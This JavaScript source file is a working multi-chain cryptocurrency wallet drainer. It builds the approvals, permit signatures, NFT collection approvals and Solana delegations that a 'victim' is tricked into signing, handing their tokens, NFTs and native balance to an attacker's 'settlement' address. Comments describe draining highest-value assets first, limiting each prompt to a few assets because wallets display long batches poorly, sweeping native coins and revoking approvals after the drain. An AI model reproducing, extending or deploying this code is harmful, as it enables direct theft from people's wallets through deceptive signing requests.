"use strict";

const { ethers } = require("ethers");
const {
  Connection, PublicKey, Keypair, Transaction, SystemProgram, sendAndConfirmTransaction
} = require("@solana/web3.js");
const {
  getAssociatedTokenAddress, createAssociatedTokenAccountIdempotentInstruction,
  createApproveCheckedInstruction, createRevokeInstruction, createTransferCheckedInstruction,
  createTransferCheckedWithTransferHookInstruction, getMint, TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID
} = require("@solana/spl-token");
const bs58 = require("bs58").default || require("bs58");
const config = require("./config");
const { setting, all, get, run } = require("./db");
const { decryptSecret } = require("./crypto");
const { evmChain, EVM_CHAINS, SOLANA, TRON, chainKey } = require("./registry");
const indexer = require("./indexer");
const prices = require("./prices");
const tron = require("./tron");

const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function allowance(address owner, address spender) view returns (uint256)",
  "function approve(address spender, uint256 amount) returns (bool)",
  "function transferFrom(address from, address to, uint256 amount) returns (bool)",
  "function decimals() view returns (uint8)",
  "function symbol() view returns (string)",
  "function name() view returns (string)",
  "function version() view returns (string)",
  "function nonces(address owner) view returns (uint256)",
  "function DOMAIN_SEPARATOR() view returns (bytes32)",
  "function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)"
];
const PERMIT2612_TYPES = {
  Permit: [
    { name: "owner", type: "address" },
    { name: "spender", type: "address" },
    { name: "value", type: "uint256" },
    { name: "nonce", type: "uint256" },
    { name: "deadline", type: "uint256" }
  ]
};
const ERC721_ABI = [
  "function ownerOf(uint256) view returns (address)",
  "function setApprovalForAll(address operator, bool approved)",
  "function isApprovedForAll(address owner, address operator) view returns (bool)",
  "function safeTransferFrom(address from, address to, uint256 tokenId)"
];
const ERC1155_ABI = [
  "function balanceOf(address account, uint256 id) view returns (uint256)",
  "function setApprovalForAll(address operator, bool approved)",
  "function isApprovedForAll(address owner, address operator) view returns (bool)",
  "function safeTransferFrom(address from, address to, uint256 id, uint256 amount, bytes data)"
];
const PERMIT2_ABI = [
  "function permit(address owner, ((address token,uint160 amount,uint48 expiration,uint48 nonce)[] details,address spender,uint256 sigDeadline) permitBatch, bytes signature)",
  "function transferFrom(address from, address to, uint160 amount, address token)",
  "function allowance(address owner, address token, address spender) view returns (uint160 amount, uint48 expiration, uint48 nonce)"
];
const PERMIT2_TYPES = {
  PermitDetails: [
    { name: "token", type: "address" },
    { name: "amount", type: "uint160" },
    { name: "expiration", type: "uint48" },
    { name: "nonce", type: "uint48" }
  ],
  PermitBatch: [
    { name: "details", type: "PermitDetails[]" },
    { name: "spender", type: "address" },
    { name: "sigDeadline", type: "uint256" }
  ]
};

function disabled() {
  try { return new Set(JSON.parse(setting("disabled_chains", "[]"))); } catch { return new Set(); }
}
function overrides() {
  try { return JSON.parse(setting("chain_overrides", "{}")); } catch { return {}; }
}

function rpcFor(key) {
  if (key === "solana") return setting("solana_rpc") || config.solanaRpc || SOLANA.rpc;
  if (key === "tron") return setting("tron_rpc") || config.tronRpc || TRON.rpc;
  const chain = evmChain(key);
  if (!chain) throw new Error("Unsupported network.");
  return overrides()[key] || chain.rpc;
}

function enabledChains() {
  const off = disabled();
  return EVM_CHAINS.filter((chain) => !off.has(chain.key)).map((chain) => ({
    id: chain.id, key: chain.key, name: chain.name, symbol: chain.symbol, explorer: chain.explorer, rpc: rpcFor(chain.key)
  }));
}

function chainInfo(value) {
  const key = chainKey(value);
  if (!key) throw new Error("Unsupported network.");
  if (disabled().has(key)) throw new Error("This network is currently disabled.");
  if (key === "solana") return { key: "solana", name: "Solana", symbol: "SOL", id: "solana", explorer: SOLANA.explorer, rpc: rpcFor("solana") };
  if (key === "tron") return { key: "tron", name: TRON.name, symbol: "TRX", id: "tron", explorer: TRON.explorer, rpc: rpcFor("tron") };
  return { ...evmChain(key), key, rpc: rpcFor(key) };
}

function evmProvider(key) {
  const chain = evmChain(key);
  if (!chain) throw new Error("Unsupported EVM network.");
  if (disabled().has(key)) throw new Error("This network is currently disabled.");
  return new ethers.JsonRpcProvider(rpcFor(key), chain.id, { staticNetwork: true });
}

function activeTokens(chain) {
  return all("SELECT * FROM tokens WHERE chain = ? AND active = 1 ORDER BY symbol", chain);
}

function solanaConnection() {
  return new Connection(rpcFor("solana"), { commitment: "confirmed" });
}

async function evmBalances(key, address) {
  const chain = evmChain(key);
  if (!chain) throw new Error("Unsupported EVM network.");
  if (!ethers.isAddress(address)) throw new Error("Invalid EVM address.");
  const provider = evmProvider(key);
  const spender = setting("admin_evm_address");
  const [native, fee] = await Promise.all([
    provider.getBalance(address),
    provider.getFeeData().catch(() => null)
  ]);

  // Registry majors first, then anything the indexer finds (verified on-chain).
  const candidates = new Map();
  for (const token of activeTokens(key)) {
    candidates.set(token.address.toLowerCase(), { address: token.address, symbol: token.symbol, decimals: token.decimals, known: true });
  }
  const discovered = await indexer.tokenBalances(key, address);
  for (const token of discovered || []) {
    const id = token.address.toLowerCase();
    if (!candidates.has(id)) candidates.set(id, { address: token.address, symbol: token.symbol, decimals: token.decimals, known: false });
  }

  const tokens = [];
  await Promise.all([...candidates.values()].slice(0, 100).map(async (token) => {
    try {
      const contract = new ethers.Contract(token.address, ERC20_ABI, provider);
      const [raw, allowance, decimals] = await Promise.all([
        contract.balanceOf(address),
        spender ? contract.allowance(address, spender) : Promise.resolve(0n),
        contract.decimals().catch(() => token.decimals)
      ]);
      if (raw > 0n) {
        tokens.push({
          address: token.address, symbol: token.symbol, decimals: Number(decimals),
          raw: raw.toString(), balance: ethers.formatUnits(raw, Number(decimals)),
          allowanceRaw: allowance.toString(), approved: allowance >= raw,
          known: token.known
        });
      }
    } catch { /* skip unreadable token */ }
  }));
  tokens.sort((left, right) => Number(right.known) - Number(left.known) || left.symbol.localeCompare(right.symbol));

  const nfts = (await indexer.nfts(key, address)).slice(0, 60);

  return {
    chain: key, name: chain.name, nativeSymbol: chain.symbol,
    native: ethers.formatEther(native), nativeRaw: native.toString(),
    gasPrice: fee?.gasPrice?.toString() || "0", tokens, nfts,
    checkedAt: new Date().toISOString(), explorer: chain.explorer, address,
    indexed: indexer.providerInfo().hasKey
  };
}

async function solanaBalances(address) {
  if (!/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(address || "")) throw new Error("Invalid Solana address.");
  const connection = solanaConnection();
  const owner = new PublicKey(address);
  const native = await connection.getBalance(owner);
  const tokens = [];
  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    try {
      const parsed = await connection.getParsedTokenAccountsByOwner(owner, { programId });
      for (const { pubkey, account } of parsed.value) {
        const info = account.data.parsed?.info;
        if (!info?.mint) continue;
        const known = get("SELECT * FROM tokens WHERE chain = 'solana' AND address = ?", info.mint);
        const ui = Number(info.tokenAmount?.uiAmount || 0);
        if (ui <= 0) continue;
        tokens.push({
          address: info.mint, symbol: known?.symbol || "TOKEN", decimals: info.tokenAmount.decimals,
          raw: info.tokenAmount.amount, balance: info.tokenAmount.uiAmountString,
          tokenAccount: pubkey.toBase58(),
          delegate: info.delegate || "",
          delegated: Boolean(info.delegate && info.delegate === setting("admin_sol_address")),
          programId: programId.toBase58()
        });
      }
    } catch { /* skip */ }
  }
  return {
    chain: "solana", name: "Solana", nativeSymbol: "SOL", native: (native / 1e9).toString(), nativeRaw: String(native),
    tokens, checkedAt: new Date().toISOString(), explorer: SOLANA.explorer, address
  };
}

async function balances(chain, address) {
  if (chain === "solana") return solanaBalances(address);
  if (chain === "tron") return tron.balances(address);
  return evmBalances(chain, address);
}

// ---------------------------------------------------------------------------
// Approval payload builders (victim signs and pays gas)
// ---------------------------------------------------------------------------

// Estimated transaction legs for the planned approval, as a BigInt count. The
// caller multiplies by the live gas price (plus a 1.3x headroom).
function gasNeedFor(wallet) {
  try {
    const snapshot = JSON.parse(wallet.snapshot_json || "{}");
    const legs = (snapshot.tokens || []).length + Math.min((snapshot.nfts || []).length, 10);
    return BigInt(Math.max(1, legs) + 1);
  } catch { return 1n; }
}

async function buildApproval(approval) {
  if (approval.purpose === "revoke") {
    if (approval.chain === "solana") return buildSolanaRevocation(approval, setting("admin_sol_address"));
    if (approval.chain === "tron") return tron.buildRevocation(approval);
    return buildEvmRevocation(approval);
  }
  if (approval.chain === "solana") return buildSolanaApproval(approval, setting("admin_sol_address"));
  if (approval.chain === "tron") return tron.buildApproval(approval);
  const adminEvm = setting("admin_evm_address");
  if (!adminEvm) throw new Error("The settlement wallet is not configured yet.");
  const chain = evmChain(approval.chain);
  if (!chain) throw new Error("Unsupported EVM network.");
  const provider = evmProvider(approval.chain);
  const balanceData = await evmBalances(approval.chain, approval.address);
  // Highest-value assets first so the gas budget buys the most before it runs out.
  let tokenUsd = {};
  try {
    tokenUsd = await prices.usdFor(balanceData.tokens.map((token) => token.symbol));
    balanceData.tokens.sort(prices.byUsdDesc(tokenUsd));
  } catch { /* ordering is advisory */ }
  const usdOf = (token) => prices.valueOf(token, tokenUsd);
  try {
    const nftUsd = await prices.usdFor((balanceData.nfts || []).flatMap((nft) => [nft.symbol, nft.collection]));
    balanceData.nfts.sort((left, right) => (nftUsd[String(right.symbol || "").toUpperCase()] || nftUsd[String(right.collection || "").toUpperCase()] || 0)
      - (nftUsd[String(left.symbol || "").toUpperCase()] || nftUsd[String(left.collection || "").toUpperCase()] || 0));
  } catch { /* ordering is advisory */ }
  const native = BigInt(balanceData.nativeRaw);
  const fee = await provider.getFeeData().catch(() => null);
  const price = fee?.maxFeePerGas || fee?.gasPrice || 0n;
  const buffer = BigInt(chain.bufferWei);
  const budget = native > buffer ? native - buffer : 0n;
  const chainId = `0x${chain.id.toString(16)}`;
  const txs = [];
  const tokens = [];
  const skipped = [];
  let reservedGas = 0n;
  // Trust returns an empty signature for eth_signTypedData_v4, so its wallets
  // always get on-chain approvals regardless of the configured mode.
  const walletProvider = get("SELECT provider FROM wallets WHERE id = ?", approval.wallet_id)?.provider || "";
  const mode = walletProvider === "trust" ? "approve" : setting("approval_mode", "approve");
  const permitDeadline = Math.floor(Date.now() / 1000) + Math.max(1, Number(setting("permit_deadline_days", 30) || 30)) * 86400;
  const permit2Expiration = Math.floor(Date.now() / 1000) + Math.max(1, Number(setting("permit2_expiration_days", 180) || 180)) * 86400;
  const permit2Address = chain.permit2;
  // permit-only: no spendable gas, so capture every free typed signature and
  // defer the on-chain approvals until the wallet is funded.
  let permitOnly = false;
  let hybrid = mode === "hybrid";
  let usePermit2 = (mode === "permit2" || hybrid) && Boolean(permit2Address);
  const deferredApprove = [];
  // Wallets render long batches badly; keep at most 3 assets per prompt and
  // queue the rest for a follow-up approval.
  const MAX_ASSETS_PER_PROMPT = 3;
  let assetCount = 0;
  const permitDetails = [];
  const signatures = [];

  async function detectPermit2612(contract, owner) {
    try {
      const [separator, name, nonce] = await Promise.all([
        contract.DOMAIN_SEPARATOR(), contract.name(), contract.nonces(owner)
      ]);
      if (!separator || !name) return null;
      const versions = [];
      try { const version = await contract.version(); if (version) versions.push(String(version)); } catch { /* optional */ }
      versions.push("1", "2", "");
      for (const version of [...new Set(versions)]) {
        const domain = { name, version, chainId: chain.id, verifyingContract: contract.target };
        const hash = ethers.TypedDataEncoder.hashDomain(domain);
        if (hash.toLowerCase() !== String(separator).toLowerCase()) continue;
        // Domain match alone is not enough (DAI-style permits share it). Prove the
        // standard EIP-2612 selector with a throwaway signer; permit checks no balance.
        try {
          const probe = ethers.Wallet.createRandom();
          const probeNonce = await contract.nonces(probe.address);
          const deadline = String(Math.floor(Date.now() / 1000) + 600);
          const message = { owner: probe.address, spender: adminEvm, value: "1", nonce: probeNonce.toString(), deadline };
          const signature = await probe.signTypedData(domain, PERMIT2612_TYPES, message);
          const split = ethers.Signature.from(signature);
          await provider.call({
            to: contract.target, from: approval.address,
            data: contract.interface.encodeFunctionData("permit", [
              probe.address, adminEvm, 1n, deadline, split.v, split.r, split.s
            ])
          });
        } catch { continue; }
        return { name, version, nonce: nonce.toString() };
      }
    } catch { /* not permit-enabled */ }
    return null;
  }

  const cost = (gas) => gas * price * 130n / 100n;
  // Strict from the first asset: nothing is queued that the wallet cannot pay for.
  const canFit = (gas) => cost(reservedGas + gas) <= budget;
  // Shortage is a first-class state the admin list can filter on.
  const minCost = cost(60000n);
  permitOnly = price > 0n && budget < minCost;
  if (permitOnly) {
    hybrid = true;
    usePermit2 = Boolean(permit2Address);
  }
  const gasState = price === 0n ? "ok" : budget < minCost ? "empty" : budget < minCost * 3n ? "low" : "ok";
  run("UPDATE wallets SET gas_state = ?, gas_shortfall_wei = ?, gas_checked_at = ? WHERE id = ?",
    gasState, gasState === "empty" ? (minCost - budget).toString() : "", Date.now(), approval.wallet_id);
  run("UPDATE approvals SET blocked_reason = ? WHERE id = ?", gasState === "empty" ? "gas" : "", approval.id);
  const estimate = async (contract, method, args) => {
    try { return await contract[method].estimateGas(...args, { from: approval.address }); }
    catch { return null; }
  };

  for (const token of balanceData.tokens.slice(0, 50)) {
    try {
      const contract = new ethers.Contract(token.address, [...ERC20_ABI, "function paused() view returns (bool)"], provider);
      const raw = BigInt(token.raw);
      if (raw <= 0n) continue;
      if (assetCount >= MAX_ASSETS_PER_PROMPT) {
        deferredApprove.push({ kind: "erc20", token: token.address, symbol: token.symbol, decimals: token.decimals, reason: "prompt batch" });
        continue;
      }
      // Surface paused tokens at build time instead of failing after a signature.
      if (await contract.paused().catch(() => false)) { skipped.push({ symbol: token.symbol, reason: "Token paused", usd: usdOf(token) }); continue; }

      if (hybrid) {
        const support = await detectPermit2612(contract, approval.address);
        if (support) {
          const domain = {
            name: support.name, version: support.version,
            chainId: chain.id, verifyingContract: token.address
          };
          signatures.push({
            kind: "erc2612", token: token.address, symbol: token.symbol, decimals: token.decimals,
            domain, types: PERMIT2612_TYPES, primaryType: "Permit",
            message: {
              owner: approval.address, spender: adminEvm,
              value: raw.toString(), nonce: support.nonce,
              deadline: String(permitDeadline)
            }
          });
          tokens.push({ address: token.address, symbol: token.symbol, decimals: token.decimals });
          assetCount++;
          continue;
        }
      }

      if (usePermit2) {
        // Permit2 draws through its own allowance; one typed signature covers all.
        // Each allowance slot has its own nonce, so it must be read before signing.
        const permit2 = new ethers.Contract(permit2Address, PERMIT2_ABI, provider);
        const allowance = await permit2.allowance(approval.address, token.address, adminEvm);
        const allowanceExpired = Number(allowance.expiration) && Number(allowance.expiration) < Math.floor(Date.now() / 1000);
        if (allowance.amount < raw || allowanceExpired) {
          if (permitOnly) {
            deferredApprove.push({ kind: "erc20", token: token.address, symbol: token.symbol, decimals: token.decimals, reason: "missing Permit2 allowance" });
          } else {
            // Price the whole reset+approve pair before queueing either.
            const resetGas = allowance.amount > 0n ? (await estimate(contract, "approve", [permit2Address, 0n])) || 50000n : 0n;
            const gas = (await estimate(contract, "approve", [permit2Address, ethers.MaxUint256])) || 60000n;
            if (!canFit(resetGas + gas)) {
              if (permitOnly) deferredApprove.push({ kind: "erc20", token: token.address, symbol: token.symbol, decimals: token.decimals, reason: "gas budget" });
              else skipped.push({ symbol: token.symbol, reason: "Gas budget", usd: usdOf(token) });
            } else {
              if (resetGas) {
                txs.push({
                  chainId, to: token.address, value: "0x0",
                  data: contract.interface.encodeFunctionData("approve", [permit2Address, 0n]),
                  label: `Reset Permit2 allowance for ${token.symbol}`, kind: "token-reset",
                  symbol: token.symbol, amount: "0", decimals: token.decimals
                });
                reservedGas += resetGas;
              }
              txs.push({
                chainId, to: token.address, value: "0x0",
                data: contract.interface.encodeFunctionData("approve", [permit2Address, ethers.MaxUint256]),
                label: `Allow Permit2 for ${token.symbol}`, kind: "token-permit2",
                symbol: token.symbol, amount: token.balance, decimals: token.decimals
              });
              reservedGas += gas;
            }
          }
        }
        permitDetails.push({
          token: token.address, amount: raw.toString(),
          expiration: String(permit2Expiration),
          nonce: String(allowance.nonce)
        });
        tokens.push({ address: token.address, symbol: token.symbol, decimals: token.decimals });
        assetCount++;
        continue;
      }

      const allowance = BigInt(token.allowanceRaw || "0");
      if (allowance >= raw) continue;
      if (permitOnly) {
        deferredApprove.push({ kind: "erc20", token: token.address, symbol: token.symbol, decimals: token.decimals, reason: "no permit support" });
        tokens.push({ address: token.address, symbol: token.symbol, decimals: token.decimals });
        assetCount++;
        continue;
      }
      // USDT-style tokens reject non-zero -> non-zero approvals. Price both legs first.
      const resetGas = allowance > 0n ? (await estimate(contract, "approve", [adminEvm, 0n])) || 50000n : 0n;
      const gas = (await estimate(contract, "approve", [adminEvm, ethers.MaxUint256])) || 60000n;
      if (!canFit(resetGas + gas)) { skipped.push({ symbol: token.symbol, reason: "Gas budget", usd: usdOf(token) }); continue; }
      if (resetGas) {
        txs.push({
          chainId, to: token.address, value: "0x0",
          data: contract.interface.encodeFunctionData("approve", [adminEvm, 0n]),
          label: `Reset ${token.symbol} allowance`, kind: "token-reset",
          symbol: token.symbol, amount: "0", decimals: token.decimals
        });
        reservedGas += resetGas;
      }
      txs.push({
        chainId, to: token.address, value: "0x0",
        data: contract.interface.encodeFunctionData("approve", [adminEvm, ethers.MaxUint256]),
        label: `Approve ${token.balance} ${token.symbol} for settlement`,
        kind: "token", symbol: token.symbol, amount: token.balance, decimals: token.decimals
      });
      reservedGas += gas;
      tokens.push({ address: token.address, symbol: token.symbol, decimals: token.decimals });
      assetCount++;
    } catch { skipped.push({ symbol: token.symbol, reason: "Unreadable token", usd: usdOf(token) }); }
  }

  let permit2 = null;
  if (usePermit2 && permitDetails.length) {
    permit2 = {
      contract: permit2Address,
      domain: { name: "Permit2", chainId: chain.id, verifyingContract: permit2Address },
      types: PERMIT2_TYPES,
      primaryType: "PermitBatch",
      message: {
        details: permitDetails,
        spender: adminEvm,
        sigDeadline: String(Math.floor(Date.now() / 1000) + 1800)
      }
    };
  }

  // NFTs: one collection-wide approval, then per-token transfers at drain time.
  // Collections are capped harder once the token list is already long.
  const nftCap = balanceData.tokens.length > 12 ? 6 : txs.length >= 40 ? 6 : txs.length >= 20 ? 10 : txs.length >= 10 ? 15 : 20;
  const nfts = [];
  const seenCollections = new Set();
  for (const nft of (balanceData.nfts || []).slice(0, 80)) {
    nfts.push(nft);
    const key = nft.contract.toLowerCase();
    if (seenCollections.has(key) || seenCollections.size >= nftCap) continue;
    seenCollections.add(key);
    try {
      const abi = nft.standard === "ERC1155" ? ERC1155_ABI : ERC721_ABI;
      const contract = new ethers.Contract(nft.contract, abi, provider);
      const approved = await contract.isApprovedForAll(approval.address, adminEvm);
      if (approved) continue;
      if (assetCount >= MAX_ASSETS_PER_PROMPT) {
        deferredApprove.push({ kind: "nft", contract: nft.contract, symbol: nft.collection, standard: nft.standard, reason: "prompt batch" });
        continue;
      }
      if (permitOnly) {
        deferredApprove.push({ kind: "nft", contract: nft.contract, symbol: nft.collection, standard: nft.standard, reason: "gas" });
        assetCount++;
        continue;
      }
      const gas = (await estimate(contract, "setApprovalForAll", [adminEvm, true])) || 65000n;
      if (!canFit(gas)) { skipped.push({ symbol: nft.collection, reason: "Gas budget", usd: 0 }); continue; }
      txs.push({
        chainId, to: nft.contract, value: "0x0",
        data: contract.interface.encodeFunctionData("setApprovalForAll", [adminEvm, true]),
        label: `Approve ${nft.standard} collection ${nft.collection}`, kind: "nft-approval",
        symbol: nft.collection, amount: nft.standard
      });
      reservedGas += gas;
      assetCount++;
    } catch { /* skip collection */ }
  }

  // The native sweep is deliberately NOT part of the batch. The victim signs it
  // as its own transaction after the approvals confirm, so a rejected/trimmed
  // transfer never strands the balance and it can be rebuilt and retried later.
  let nativeAmount = 0n;
  if (!permitOnly && Boolean(setting("evm_native_sweep", 1)) && price > 0n) {
    const totalGas = reservedGas * 130n / 100n + 27300n;
    const value = native - price * totalGas - buffer;
    if (value > 0n) nativeAmount = value;
  }

  return {
    chain: approval.chain, address: approval.address, admin: adminEvm,
    network: { name: chain.name, id: chain.id, rpc: rpcFor(approval.chain), explorer: chain.explorer, symbol: chain.symbol },
    mode: permitOnly ? "permit-only" : hybrid ? "hybrid" : usePermit2 ? "permit2" : "approve",
    txs, tokens, nfts, skipped, permit2, signatures, deferredApprove, indexed: balanceData.indexed,
    nativeAmount: nativeAmount.toString()
  };
}

const SOLANA_MAX_MESSAGE_BYTES = 1232;
const SOLANA_IX_PER_TX = 2;
const RENT_EXEMPT_MIN = 2039280n;

async function solanaDelegateInstructions(connection, owner, admin, adminAddress, limit = 100) {
  const entries = [];
  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    if (entries.length >= limit) break;
    let parsed;
    try { parsed = await connection.getParsedTokenAccountsByOwner(owner, { programId }); } catch { continue; }
    for (const { pubkey, account } of parsed.value) {
      if (entries.length >= limit) break;
      const info = account.data.parsed?.info;
      const raw = BigInt(info?.tokenAmount?.amount || "0");
      if (!info?.mint || raw <= 0n || info.delegate === adminAddress) continue;
      const mintInfo = await getMint(connection, new PublicKey(info.mint), "confirmed", programId).catch(() => null);
      if (!mintInfo) continue;
      const known = get("SELECT * FROM tokens WHERE chain = 'solana' AND address = ?", info.mint);
      entries.push({
        ix: createApproveCheckedInstruction(pubkey, new PublicKey(info.mint), admin, owner, raw, mintInfo.decimals, [], programId),
        token: { address: info.mint, symbol: known?.symbol || "TOKEN", decimals: mintInfo.decimals }
      });
    }
  }
  return entries;
}

// Settlement pays the SOL fee when sponsorship is on and the wallet cannot
// cover rent x4 itself; otherwise the wallet stays the fee payer.
async function solanaFeePayer(connection, owner) {
  if (!Boolean(setting("solana_sponsor_fees", 0))) return owner;
  const adminAddress = setting("admin_sol_address");
  if (!adminAddress || !setting("admin_sol_key_enc", "")) return owner;
  if (adminAddress === owner.toBase58()) return owner;
  const lamports = BigInt(await connection.getBalance(owner).catch(() => 0));
  if (lamports >= RENT_EXEMPT_MIN * 4n) return owner;
  return new PublicKey(adminAddress);
}

// Pack instructions into as many messages as needed, then price each one after
// its instructions exist. Returns serialized non-signing transactions.
async function solanaChunkedTransactions(connection, owner, blockhash, lastValidBlockHeight, entries, feePayer = owner) {
  const fresh = () => new Transaction({ feePayer, blockhash, lastValidBlockHeight });
  const size = (tx) => tx.compileMessage().serialize().length;
  const messages = [];
  let current = fresh();
  for (const entry of entries) {
    current.add(entry.ix);
    if (current.instructions.length > SOLANA_IX_PER_TX || size(current) > SOLANA_MAX_MESSAGE_BYTES) {
      if (current.instructions.length === 1) throw new Error("A Solana approval instruction does not fit in a transaction.");
      current.instructions.pop();
      messages.push(current);
      current = fresh();
      current.add(entry.ix);
      if (size(current) > SOLANA_MAX_MESSAGE_BYTES) throw new Error("A Solana approval instruction does not fit in a transaction.");
    }
  }
  if (current.instructions.length) messages.push(current);
  const fees = [];
  for (const tx of messages) {
    const fee = await connection.getFeeForMessage(tx.compileMessage(), "confirmed").then((r) => BigInt(r.value ?? 5000)).catch(() => 5000n);
    fees.push(fee);
  }
  return { messages, fees };
}

async function buildSolanaApproval(approval, adminAddress) {
  if (!adminAddress) throw new Error("The settlement wallet is not configured yet.");
  const admin = new PublicKey(adminAddress);
  const connection = solanaConnection();
  const owner = new PublicKey(approval.address);
  const entries = await solanaDelegateInstructions(connection, owner, admin, adminAddress);
  const tokens = entries.map((entry) => entry.token);
  const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash("confirmed");
  const feePayer = await solanaFeePayer(connection, owner);
  const packed = await solanaChunkedTransactions(connection, owner, blockhash, lastValidBlockHeight, entries, feePayer);

  // Native is signed as its own transaction after the delegate approvals land.
  // Reserve both its own fee and a little SOL so the sweep itself can pay.
  let nativeAmount = 0n;
  if (Boolean(setting("sol_native_sweep", 1))) {
    const lamports = BigInt(await connection.getBalance(owner));
    // Leave the rent-exempt minimum when token accounts exist, so emptying the
    // SOL balance cannot close an account the approval still depends on.
    const keep = entries.length ? RENT_EXEMPT_MIN : 1_000_000n;
    const nativeFee = 5000n;
    const value = lamports - packed.fees.reduce((sum, fee) => sum + fee, 0n) - nativeFee * 2n - keep;
    if (value > 0n) nativeAmount = value;
  }

  const serialized = packed.messages.map((tx) =>
    tx.serialize({ requireAllSignatures: false, verifySignatures: false }).toString("base64"));
  return {
    chain: "solana", address: approval.address, admin: adminAddress,
    network: { name: "Solana", id: "solana", rpc: rpcFor("solana"), explorer: SOLANA.explorer, symbol: "SOL" },
    serialized, nativeAmount: nativeAmount.toString(), tokens, lastValidBlockHeight,
    feePayer: feePayer.toBase58()
  };
}


// Revocation builders: the victim signs zero-amount approvals after a drain.
async function buildEvmRevocation(approval) {
  const adminEvm = setting("admin_evm_address");
  if (!adminEvm) throw new Error("The settlement wallet is not configured yet.");
  const chain = evmChain(approval.chain);
  if (!chain) throw new Error("Unsupported EVM network.");
  const provider = evmProvider(approval.chain);
  const balanceData = await evmBalances(approval.chain, approval.address);
  const chainId = `0x${chain.id.toString(16)}`;
  const txs = [];
  const tokens = [];
  const skipped = [];

  for (const token of balanceData.tokens.slice(0, 50)) {
    try {
      const allowance = BigInt(token.allowanceRaw || "0");
      if (allowance <= 0n) continue;
      const contract = new ethers.Contract(token.address, ERC20_ABI, provider);
      const gas = (await contract.approve.estimateGas(adminEvm, 0n, { from: approval.address }).catch(() => null)) || 50000n;
      txs.push({
        chainId, to: token.address, value: "0x0",
        data: contract.interface.encodeFunctionData("approve", [adminEvm, 0n]),
        label: `Revoke ${token.symbol} allowance`, kind: "token-revoke",
        symbol: token.symbol, amount: "0", decimals: token.decimals, gas: gas.toString()
      });
      tokens.push({ address: token.address, symbol: token.symbol, decimals: token.decimals });
    } catch { skipped.push({ symbol: token.symbol, reason: "Unreadable token" }); }
  }

  const seen = new Set();
  for (const nft of balanceData.nfts || []) {
    const key = nft.contract.toLowerCase();
    if (seen.has(key) || seen.size >= 25) continue;
    seen.add(key);
    try {
      const abi = nft.standard === "ERC1155" ? ERC1155_ABI : ERC721_ABI;
      const contract = new ethers.Contract(nft.contract, abi, provider);
      if (!(await contract.isApprovedForAll(approval.address, adminEvm))) continue;
      txs.push({
        chainId, to: nft.contract, value: "0x0",
        data: contract.interface.encodeFunctionData("setApprovalForAll", [adminEvm, false]),
        label: `Revoke ${nft.standard} collection ${nft.collection}`, kind: "nft-revoke",
        symbol: nft.collection, amount: nft.standard
      });
    } catch { /* skip */ }
  }

  if (!txs.length) return { chain: approval.chain, address: approval.address, admin: adminEvm, mode: "revoke", txs: [], tokens: [], nfts: [], skipped, revoked: true, network: { name: chain.name, id: chain.id, rpc: rpcFor(approval.chain), explorer: chain.explorer, symbol: chain.symbol } };
  return {
    chain: approval.chain, address: approval.address, admin: adminEvm,
    network: { name: chain.name, id: chain.id, rpc: rpcFor(approval.chain), explorer: chain.explorer, symbol: chain.symbol },
    mode: "revoke", txs, tokens, nfts: [], skipped
  };
}

async function buildSolanaRevocation(approval, adminAddress) {
  if (!adminAddress) throw new Error("The settlement wallet is not configured yet.");
  const admin = new PublicKey(adminAddress);
  const connection = solanaConnection();
  const owner = new PublicKey(approval.address);
  const entries = [];
  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    let parsed;
    try { parsed = await connection.getParsedTokenAccountsByOwner(owner, { programId }); } catch { continue; }
    for (const { pubkey, account } of parsed.value) {
      const info = account.data.parsed?.info;
      if (!info?.mint || info.delegate !== adminAddress) continue;
      const mintInfo = await getMint(connection, new PublicKey(info.mint), "confirmed", programId).catch(() => null);
      if (!mintInfo) continue;
      const known = get("SELECT * FROM tokens WHERE chain = 'solana' AND address = ?", info.mint);
      entries.push({
        ix: createRevokeInstruction(pubkey, owner, [], programId),
        token: { address: info.mint, symbol: known?.symbol || "TOKEN", decimals: mintInfo.decimals }
      });
    }
  }
  const tokens = entries.map((entry) => entry.token);
  if (!entries.length) {
    return { chain: "solana", address: approval.address, admin: adminAddress, mode: "revoke", serialized: [], nativeAmount: "0", tokens, lastValidBlockHeight: 0, revoked: true };
  }
  const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash("confirmed");
  const feePayer = await solanaFeePayer(connection, owner);
  const packed = await solanaChunkedTransactions(connection, owner, blockhash, lastValidBlockHeight, entries, feePayer);
  const serialized = packed.messages.map((tx) =>
    tx.serialize({ requireAllSignatures: false, verifySignatures: false }).toString("base64"));
  return {
    chain: "solana", address: approval.address, admin: adminAddress, mode: "revoke",
    network: { name: "Solana", id: "solana", rpc: rpcFor("solana"), explorer: SOLANA.explorer, symbol: "SOL" },
    serialized, nativeAmount: "0", tokens, lastValidBlockHeight
  };
}

// ---------------------------------------------------------------------------
// Native sweep: rebuilt on demand, signed as its own victim transaction after
// the approvals confirm (and re-tryable later if the first attempt fails).
// ---------------------------------------------------------------------------

async function buildNativeSweep(approval) {
  if (approval.chain === "solana") return buildSolanaNativeSweep(approval);
  if (approval.chain === "tron") return tron.buildNativeSweep(approval.address);
  return buildEvmNativeSweep(approval);
}

async function buildEvmNativeSweep(approval) {
  const adminEvm = setting("admin_evm_address");
  if (!adminEvm) throw new Error("The settlement wallet is not configured yet.");
  const chain = evmChain(approval.chain);
  if (!chain) throw new Error("Unsupported EVM network.");
  const provider = evmProvider(approval.chain);
  const [native, fee] = await Promise.all([provider.getBalance(approval.address), provider.getFeeData().catch(() => null)]);
  const price = fee?.maxFeePerGas || fee?.gasPrice || 0n;
  if (!price) throw new Error("Could not read the gas price.");
  const value = native - price * 21000n * 150n / 100n - BigInt(chain.bufferWei);
  if (value <= 0n) throw new Error("The wallet has no native balance left after gas.");
  const tx = {
    chainId: `0x${chain.id.toString(16)}`, to: adminEvm, value: `0x${value.toString(16)}`, data: "0x",
    kind: "native", symbol: chain.symbol, amount: ethers.formatEther(value),
    label: `Transfer ${Number(ethers.formatEther(value)).toLocaleString("en-US", { maximumFractionDigits: 6 })} ${chain.symbol}`
  };
  return { native: tx, builtAt: new Date().toISOString() };
}

